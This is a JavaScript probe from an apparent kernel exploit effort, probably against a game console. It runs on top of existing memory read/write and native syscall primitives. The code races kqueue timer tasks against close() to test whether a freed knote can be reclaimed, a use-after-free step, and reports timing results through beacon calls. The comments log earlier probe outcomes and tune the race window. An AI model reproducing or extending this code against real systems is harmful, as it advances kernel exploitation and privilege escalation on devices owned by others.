// probe425 — measure fire spread + drain, then close 200 us after the arm.
//
// probe424: control 8/8 (timer fires), but a 1 ms sleep before close gave
// oracle 0/0. A task that has EXECUTED is gone; only tasks still queued at
// close() reference a knote that armD can reclaim. The 1 ms sleep let the
// single SceFastTaskq worker execute everything.
//
// This probe measures the timeline directly, then retries with a 200 us wait:
//   R1  arm kqM1 (1200 x 100 us), poll immediately  -> n0
//       n0 = tasks executed by arm end (capped 64). n0==0 means the worker did
//       not run during the arm; n0==64 means it drains concurrently/fast.
//   R2  arm kqM2, sleep 200 us, poll                -> n1
//       n1 = tasks executed within 200 us of arm end.
//   R3  arm kqA, sleep 200 us, close kqA, arm kqD
//   R4  sleep 500 ms, poll kqD                      -> n2
//   R5  sleep 2 s, poll kqD                         -> n3
//
// R1/R2 leave ~1100 queued tasks each as a decoy backlog ahead of kqA, which
// also keeps the worker busy while kqA's tasks are being enqueued.
//
// Rounds: 0 create | 1 measure0 | 2 measure200 | 3 trigger | 4 poll | 5 poll
const SYS = { kqueue: 362, kevent: 363, close: 6, nanosleep: 240 };
const K = 1200, M = 64;
const PAST_NS = 100000;          // 100 us clamp floor
let ch = 0, chOri = 0, evbuf = 0, tsBurst = 0, tsLong = 0, tsZero = 0;
let sleep200 = 0, sleep500 = 0, sleep2s = 0;
let kqM1 = -1, kqM2 = -1, kqA = -1, kqD = -1;
let armM1 = -2, n0 = -2, armM2 = -2, waitM2 = -2, n1 = -2;
let armA = -2, waitA = -2, clsA = -2, armD = -2, n2 = -2, n3 = -2;
let ident = -1, flags = 0, dat = 0;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;   // 128-bit fixed point: 2^64 == 1 s
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1); // filter -15, EV_ADD|EV_ONESHOT
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  chOri = malloc(M * 0x20);
  evbuf = malloc(M * 0x20);
  tsBurst = malloc(16); tsLong = malloc(16); tsZero = malloc(16);
  sleep200 = malloc(16); sleep500 = malloc(16); sleep2s = malloc(16);
  setTs(tsBurst, 0, frac64(PAST_NS));
  setTs(tsLong, 99, 0n);
  write64(sleep200, 0n); write64(sleep200 + 8, 200000n);      // 200 us
  write64(sleep500, 0n); write64(sleep500 + 8, 500000000n);   // 500 ms
  write64(sleep2s, 2n); write64(sleep2s + 8, 0n);             // 2 s
  write64(tsZero, 0n); write64(tsZero + 8, 0n);
  fillkev(ch, K, 0x1000, tsBurst);
  fillkev(chOri, M, 0x7000, tsLong);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueM1' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueM2' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueD' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) return [
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqM1, ch, K, 0, 0, 0], tag: 'armM1' },
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqM1, 0, 0, evbuf, M, tsZero], tag: 'pollM1' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 2) return [
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqM2, ch, K, 0, 0, 0], tag: 'armM2' },
    { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep200, 0], tag: 'waitM2' },
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqM2, 0, 0, evbuf, M, tsZero], tag: 'pollM2' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 3) return [
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'armA' },
    { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep200, 0], tag: 'waitA' },
    { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'closeA' },
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, chOri, M, 0, 0, 0], tag: 'armD' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 4) return [
    { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep500, 0], tag: 'wait500' },
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, tsZero], tag: 'poll500' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  return [
    { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep2s, 0], tag: 'wait2s' },
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, tsZero], tag: 'poll2s' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { kqM1 = num(v[1]); kqM2 = num(v[2]); kqA = num(v[3]); kqD = num(v[4]); return false; }
  if (R === 1) {
    armM1 = num(v[1]); n0 = num(v[2]);
    beacon('P425M0', `arm=${armM1}|n=${n0}`);
    return false;
  }
  if (R === 2) {
    armM2 = num(v[1]); waitM2 = num(v[2]); n1 = num(v[3]);
    beacon('P425M1', `arm=${armM2}|wait=${waitM2}|n=${n1}`);
    return false;
  }
  if (R === 3) {
    armA = num(v[1]); waitA = num(v[2]); clsA = num(v[3]); armD = num(v[4]);
    beacon('P425B', `armA=${armA}|wait=${waitA}|close=${clsA}|armD=${armD}|K=${K}`);
    return false;
  }
  const nv = num(v[2]);
  if (R === 4) n2 = nv; else n3 = nv;
  if (nv > 0) {
    const parts = [];
    const lim = Math.min(nv, 8);
    for (let k = 0; k < lim; k++) {
      try {
        const b = evbuf + k * 0x20;
        const id = read_uint32(read_memory(b, 4, 'c'), 0);
        const fl = read_uint32(read_memory(b + 8, 4, 'c'), 0);
        const da = read_uint32(read_memory(b + 0x10, 4, 'c'), 0);
        parts.push(`0x${id.toString(16)}/${fl.toString(16)}/${da}`);
      } catch (x) { parts.push('?'); }
    }
    beacon(`P425EV${R}`, `n=${nv}|` + parts.join(','));
    try {
      ident = read_uint32(read_memory(evbuf, 4, 'c'), 0);
      flags = read_uint32(read_memory(evbuf + 8, 4, 'c'), 0);
      dat = read_uint32(read_memory(evbuf + 0x10, 4, 'c'), 0);
    } catch (x) {}
  }
  beacon(`P425POLL${R}`, `n=${nv}`);
  return false;
}
function poc_finish() {
  beacon('P425', `kq=${kqM1},${kqM2},${kqA},${kqD}|n0=${n0}|n1=${n1}|main=${armA},${waitA},${clsA},${armD}|poll=${n2}/${n3}|ev=${ident}/${flags}/${dat}`);
}
